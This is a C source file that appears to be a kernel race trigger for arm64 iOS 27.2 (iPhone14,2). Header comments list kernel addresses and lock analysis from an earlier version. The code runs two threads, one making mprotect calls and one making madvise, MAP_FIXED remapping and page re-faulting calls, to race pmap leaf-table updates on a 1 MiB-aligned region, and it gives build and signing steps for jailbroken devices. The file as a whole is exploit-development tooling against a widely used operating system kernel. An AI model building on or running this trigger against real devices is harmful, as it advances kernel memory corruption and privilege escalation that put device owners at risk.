// trigger_v2.c — arm64 iOS 27.2 (iPhone14,2) concurrent leaf-table trigger
//
// Static review of trigger.c found one fatal blocker:
//   vm_map_protect (0xfffffff00a30898c) acquires an EXCLUSIVE lck_rw on
//   map+0x30 at 0xa308b20 (bl 0xa24a9a8) and only releases it at 0xa308ea4
//   (bl 0xa24a910). pmap_protect_options (0xa398104) -> 0xa3979e0 -> ep43/ep44
//   runs INSIDE that critical section. Two mprotect threads on the same vm_map
//   therefore cannot overlap at 0xa3979e0; trigger.c serializes them.
//
// v2 keeps mprotect as lock domain A and adds lock domain B: user-space
// operations that drive vm_object / pmap paths without holding the same
// vm_map exclusive lock (candidate: 0xa3283f4 -> 0xa3979e0 via 0xa314044 /
// 0xa314420 under vm_object_lock, not vm_map_lock).
//
// Build: xcrun --sdk iphoneos clang -arch arm64 -O2 -pthread trigger_v2.c -o trigger_v2
// Sign:  ldid -S trigger_v2   (needs jailbroken / developer-signed env or Corellium)
//
// NOTE: Domain B is a static candidate (syscall table / MIG tables are
// chained-fixup encoded in the release kernelcache). Confirm with KProbe
// checkpoints on device before treating a hit as a real race.

#include <pthread.h>
#include <sys/mman.h>
#include <mach/mach.h>
#include <mach/vm_map.h>
#include <stdio.h>
#include <stdlib.h>
#include <errno.h>
#include <stdint.h>
#include <stdatomic.h>
#include <unistd.h>

#define TW_PAGE_SIZE 0x4000U      // A15 / T8110: 16 KiB
#define NPAGES    64           // 64 * 16 KiB = 1 MiB (one leaf-table-sized span)
#define DEFAULT_ITERS 200000L

static long g_iters = DEFAULT_ITERS;

// Optional: compile with -DMODE_SERIAL_BASELINE to reproduce trigger.c
// (two mprotect threads on the same map) as a control group.

static char      *region;
static size_t     region_len;
static atomic_int go = 0;
static atomic_long a_calls = 0, b_calls = 0;
static atomic_long a_err = 0, b_err = 0;

static inline void spin_until_go(void) {
    while (!atomic_load_explicit(&go, memory_order_acquire)) {
        __asm__ volatile("yield" ::: "memory");
    }
}

static void *thread_protect(void *arg) {
    int prot = (int)(intptr_t)arg;
    spin_until_go();
    for (long i = 0; i < g_iters; i++) {
        atomic_fetch_add_explicit(&a_calls, 1, memory_order_relaxed);
        if (mprotect(region, region_len, prot) != 0) {
            atomic_fetch_add_explicit(&a_err, 1, memory_order_relaxed);
        }
        // Alternate prot so pmap_protect_options cannot early-out on an
        // unchanged protection mask (the original never varied its own arg).
        prot = (prot == PROT_READ) ? (PROT_READ | PROT_WRITE) : PROT_READ;
    }
    return NULL;
}

static void *thread_object(void *arg) {
    (void)arg;
    spin_until_go();
    for (long i = 0; i < g_iters; i++) {
        atomic_fetch_add_explicit(&b_calls, 1, memory_order_relaxed);
        // Domain B: vm_object / pmap side, no exclusive vm_map_lock on A's map.
        // MADV_FREE drives vm_object_page_remove-style paths; MAP_FIXED
        // re-establishment + write fault drives pmap_enter_options-style paths.
#ifdef MADV_DONTNEED
        if (madvise(region, region_len, MADV_DONTNEED) != 0)
            atomic_fetch_add_explicit(&b_err, 1, memory_order_relaxed);
#else
        if (madvise(region, region_len, MADV_FREE) != 0)
            atomic_fetch_add_explicit(&b_err, 1, memory_order_relaxed);
#endif
        if (mmap(region, region_len, PROT_READ | PROT_WRITE,
                 MAP_FIXED | MAP_PRIVATE | MAP_ANONYMOUS, -1, 0) == MAP_FAILED) {
            atomic_fetch_add_explicit(&b_err, 1, memory_order_relaxed);
            continue;
        }
        // Re-fault every page so pmap_enter_options actually runs.
        for (size_t off = 0; off < region_len; off += TW_PAGE_SIZE)
            region[off] = (char)(i & 0xff);
    }
    return NULL;
}

int main(int argc, char **argv) {
    if (argc > 1) {
        long v = strtol(argv[1], NULL, 10);
        if (v > 0) g_iters = v;
    }
    region_len = TW_PAGE_SIZE * NPAGES;
    // mmap gives page-aligned addresses; align to 1 MiB explicitly so the
    // whole range sits inside a single leaf-table span when stride is 1 MiB.
    void *raw = mmap(NULL, region_len + (1U << 20), PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (raw == MAP_FAILED) { perror("mmap"); return 1; }
    uintptr_t aligned = ((uintptr_t)raw + (1U << 20) - 1) & ~((uintptr_t)(1U << 20) - 1);
    region = (char *)aligned;
    for (size_t i = 0; i < region_len; i += TW_PAGE_SIZE) region[i] = 1;

    printf("region=%p len=0x%zx (1MiB-aligned) iters=%ld\n",
           (void *)region, region_len, g_iters);
    fflush(stdout);

    pthread_t t1, t2;
#ifdef MODE_SERIAL_BASELINE
    // Control group: matches trigger.c — strictly serialized by vm_map_lock.
    if (pthread_create(&t1, NULL, thread_protect, (void *)(intptr_t)PROT_READ) ||
        pthread_create(&t2, NULL, thread_protect, (void *)(intptr_t)(PROT_READ | PROT_WRITE))) {
        perror("pthread_create"); return 1;
    }
#else
    if (pthread_create(&t1, NULL, thread_protect, (void *)(intptr_t)PROT_READ) ||
        pthread_create(&t2, NULL, thread_object, NULL)) {
        perror("pthread_create"); return 1;
    }
#endif
    atomic_store_explicit(&go, 1, memory_order_release);
    pthread_join(t1, NULL);
    pthread_join(t2, NULL);

    printf("done: A=%ld(err=%ld) B=%ld(err=%ld)\n",
           atomic_load(&a_calls), atomic_load(&a_err),
           atomic_load(&b_calls), atomic_load(&b_err));
    return 0;
}
